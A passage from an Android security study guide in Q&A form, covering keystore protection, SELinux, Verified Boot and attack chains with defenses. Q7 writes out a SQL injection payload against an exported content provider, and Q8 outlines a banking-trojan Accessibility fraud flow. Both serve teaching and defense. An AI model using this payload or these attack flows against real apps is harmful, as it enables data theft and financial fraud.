**The fundamental reason security controls fail**: Every client-side security control runs on hardware the attacker controls. If an attacker can run code inside your process (which Frida achieves via root access), they can modify any check. The only checks that survive are those enforced by hardware you do not control — like the TEE, or server-side verification.

---

### Q6: What is the difference between hardware-backed keystore and software keystore on Android? When does each matter?

**Answer**: The Android Keystore system allows apps to generate and store cryptographic keys that persist securely. The crucial distinction is WHERE the key material lives.

**Software Keystore**:
- Keys are encrypted using a master key and stored in /data/misc/keystore/ by the keystore daemon
- With root access, an attacker might be able to extract the master key and consequently all stored keys
- Available on all Android devices

**Hardware-Backed Keystore (TEE-backed)**:
- Keys are generated inside the Trusted Execution Environment (ARM TrustZone)
- The key material never leaves the TEE — ever
- When an app requests a cryptographic operation, the TEE performs it and returns only the result
- Even with root access on the Android OS, the key material cannot be extracted
- Available on most modern Android phones

**StrongBox** (Android 9+):
- Keys generated in a dedicated, physically separate secure chip (Google's Titan M in Pixel phones)
- Even stronger than TEE — separate power supply, dedicated flash, physical tamper resistance

**How to check**:
```java
KeyInfo keyInfo = (KeyInfo) keyFactory.getKeySpec(privateKey, KeyInfo.class);
boolean isHardwareBacked = keyInfo.isInsideSecureHardware();
```

**When it matters**:
- **Banking auth**: A hardware-backed key signing authentication tokens cannot be extracted and used from another device
- **FIDO2 / passkeys**: The attestation guarantee requires hardware-backed keys
- **DRM**: Widevine L1 requires keys to be protected in the TEE
- **Biometric auth**: Biometric templates and the keys protecting them should be TEE-backed

If your app uses software keystore for sensitive keys, a sufficiently privileged attacker (root) may extract them. For any serious security application, hardware-backed keystore is mandatory.

---

### Q7: Describe three real-world attack chains against Android apps and how each would be defended.

**Answer**:

**Attack Chain 1: Exported Content Provider to SQL Injection to Data Exfiltration**

Attack: App exports a content provider without requiring caller permissions. The SQL query is constructed by concatenating URI parameters directly into the SQL statement. An attacker app queries the provider with SQL injection payload (content://com.victim/users/1 OR 1=1 --). This returns all user records.

Defense:
- Do not export content providers unless necessary (android:exported="false")
- If export is required, define a custom permission with protectionLevel="signature"
- Use parameterized queries exclusively
- Validate and sanitize the URI path segment

**Attack Chain 2: WebView + addJavascriptInterface + File Access to File Read**

Attack: App uses WebView to display user-provided URLs and has added a Java bridge with addJavascriptInterface. The bridge has a method to read files and the WebView has file access enabled. Attacker gets user to visit a malicious URL. Malicious JavaScript reads sensitive files and exfiltrates them.

Defense:
- Do not load untrusted URLs in WebViews that have JavaScript interfaces
- Validate URLs against an allowlist before loading
- Disable file access: webView.getSettings().setAllowFileAccess(false)
- Consider whether JavaScript interface is necessary at all

**Attack Chain 3: OAuth Deep Link Hijacking to Token Theft**

Attack: App implements OAuth with custom URL scheme (myapp://oauth/callback) as redirect URI. Malicious app registers the same scheme. User initiates login, authorization server redirects to myapp://oauth/callback?code=... Malicious app extracts auth code and exchanges it for tokens.

Defense:
- Use HTTPS redirect URIs with Android App Links (Digital Asset Links). A file at https://yourdomain.com/.well-known/assetlinks.json links the domain to your app's signing certificate. Malicious apps cannot claim your HTTPS domain.
- Use PKCE (Proof Key for Code Exchange) — even if the auth code is stolen, it is useless without the code_verifier that only your app generated

---

### Q8: How do banking trojans use the Accessibility Service to perform fraud, and what makes this attack so difficult to defend against?

**Answer**: Android's Accessibility Service API allows apps to read screen content and perform UI interactions. Banking trojans weaponize this in Automated Transfer Systems (ATS).

**The attack flow**:
1. User installs malware (disguised as a utility app or received via phishing)
2. Malware requests Accessibility Service permission through social engineering
3. Once granted, AccessibilityService.onAccessibilityEvent() fires for every screen change
4. Malware monitors for banking apps
5. Malware can read every text field, button, and UI element on screen
6. Malware navigates the banking app using simulated clicks (no touch events, uses performAction(ACTION_CLICK))
7. Reads account balance, navigates to transfer, fills beneficiary account (attacker's money mule), fills amount, confirms
8. Meanwhile, overlay attack shows fake loading screen to hide what is happening
9. Transaction complete, malware dismisses overlay, user sees normal banking screen

**Why it is extremely hard to defend against**:

From the app perspective: The accessibility service is operating at the same privilege level as any other app. From your banking app's perspective, a human is clicking through it normally.

From the OS perspective: Android intentionally designed Accessibility Service to be able to interact with any app. Blocking it for accessibility apps would break legitimate use cases for disabled users.

**What can be done**:

On-device detection (limited): Banking apps can check if any Accessibility Services are running:
Settings.Secure.getString(resolver, Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES)
And alert or refuse to run if suspicious services are detected. But this creates false positives for users with legitimate accessibility apps.

Server-side anomaly detection (most effective): Flag transactions that happen unusually fast, at odd hours, or to new beneficiaries. Require additional verification for transfers above thresholds. Monitor for the pattern: new beneficiary added + large transfer within minutes.

User education: The most impactful defense is preventing malware installation in the first place. Do not install apps from outside Play Store. Do not grant Accessibility permission to apps that do not genuinely need it.

---

### Q9: Explain SELinux on Android. How does it complement the application sandbox, and what kinds of attacks does it stop?

**Answer**: SELinux (Security-Enhanced Linux) implements Mandatory Access Control (MAC) on Android, complementing the existing Discretionary Access Control (DAC) provided by Unix file permissions.

**DAC vs MAC**:
- DAC: Resource owner decides access. If you own a file and chmod it 777, it is world-readable. The Android sandbox uses DAC.
- MAC: A central policy decides access, regardless of ownership. Even the resource owner cannot override MAC policy.

**How SELinux works on Android**:
Every process has a security type (domain): untrusted_app, system_app, mediaserver, surfaceflinger, installd, etc.
Every file, socket, and device has a security label: app_data_file, system_file, socket_file, etc.
A policy ruleset defines what each type can do with each label.

**What SELinux stops**:

1. **Lateral movement after vulnerability**: If an attacker exploits a bug in mediaserver, SELinux constrains what they can do next. The mediaserver domain has no permission to access contacts, call history, or camera — even if the attacker has code execution in that process.

2. **Privilege escalation path limitation**: To gain full system access, an attacker typically needs to exploit multiple things: a vulnerability to get code execution, and then find an SELinux policy gap.

3. **Confused deputy attacks**: A high-privilege process with a Binder vulnerability might be exploitable by a low-privilege app. SELinux can limit what the high-privilege process can do on behalf of the attacker.

**SELinux in practice for security testing**:
- getenforce — "Enforcing" means SELinux is active; "Permissive" means violations are logged but not blocked (root exploits often set this to Permissive)
- adb shell ps -Z — Shows SELinux context for all running processes
- adb shell ls -Z /data/data/ — Shows file security labels

When a device is compromised and SELinux is set to Permissive, it indicates root access has been achieved, removing the last major barrier between the attacker and everything on the device.

---

### Q10: What is Android Verified Boot (AVB) and how does it protect against persistent threats? What are its limitations?

**Answer**: Android Verified Boot (AVB) is a security mechanism that cryptographically verifies the integrity of every piece of software loaded during boot, creating an unbroken chain of trust from hardware to OS.

**Chain of Trust**:
Starting from the hardware: the SoC contains a burned-in public key (hardware root of trust). The bootloader is verified using this key. The bootloader verifies the boot image (kernel + ramdisk). The kernel's dm-verity verifies the system partition block-by-block as files are read. Google Play's system verifies installed apps.

**dm-verity technical details**:
The system partition is made read-only. A hash tree (Merkle tree) is computed over all blocks. The root hash of this tree is signed by Google/OEM. At runtime, when any block is read, the kernel computes its hash and verifies it against the stored hash tree. Modified blocks are detected and result in I/O errors.

**AVB2 additions**:
- Rollback protection: A version counter stored in tamper-evident hardware prevents downgrading to older vulnerable versions
- Descriptors: Each partition has a descriptor containing expected hash or hash tree footer
- VBMeta structure: A central metadata structure that ties all partition verifications together

**What Verified Boot prevents**:
- Persistent system-level rootkits that modify /system partition files are detected on next boot
- Bootkit malware that modifies the bootloader is caught by the hardware root of trust
- Downgrade attacks (with AVB2 rollback protection)

**Critical Limitations**:

1. **Unlocked bootloaders**: Developers can unlock bootloaders, which disables AVB verification. Unlocked devices show a warning at boot but are unprotected by AVB.

2. **Runtime attacks**: AVB only verifies the state at boot time. Malware that runs in memory without modifying files on disk is not detected by AVB.

3. **Verified code can still have vulnerabilities**: The boot chain verifies that the OS is what the vendor shipped. It does not verify that the shipped code is bug-free.

4. **Vendor trust**: You are trusting that the OEM/Google correctly signed good code. If the OEM ships a backdoor in their signed firmware, AVB will happily load it as "verified."

5. **Pre-installation supply chain attacks**: Triada-style malware pre-installed in the system partition before reaching the consumer is "verified" by AVB because the signature is valid — the malware is what the compromised manufacturer shipped.

6. **Sophisticated persistence bypasses**: As demonstrated by advanced actors like NSO Group, some TEE vulnerabilities can write to persistent storage that survives factory resets and AVB verification.

AVB is a strong, well-engineered defense against the vast majority of persistent threats. It significantly raises the bar and makes Android meaningfully more secure against the class of attacks that plant persistent backdoors in system files. It is not a silver bullet.

---

## Summary

Android's security model is a layered system, and understanding every layer — from the Linux kernel to the application framework to the TEE — is essential for both defending and testing Android applications. The key insights:

1. **The sandbox is the foundation** — but it is only as strong as the kernel beneath it
2. **Permissions are the permission system** — enforced by Binder at the kernel level, but only meaningful if apps implement them correctly
3. **Static and dynamic analysis are complementary** — start with APK analysis to understand the attack surface, then use Frida/objection to verify findings at runtime
4. **Client-side controls are inherently weak** — root detection, certificate pinning, and obfuscation raise the cost of attacks but do not prevent them against determined adversaries
5. **Server-side validation is the real defense** — hardware-backed attestation, anomaly detection, and proper API security survive even full device compromise
6. **The threat landscape is evolving** — from simple overlay attacks to sophisticated Accessibility Service ATS to supply chain attacks via malicious SDKs, the attack surface is wide and dynamic
7. **Defense in depth is the only viable strategy** — no single control is sufficient; layer multiple defenses so attackers must defeat all of them
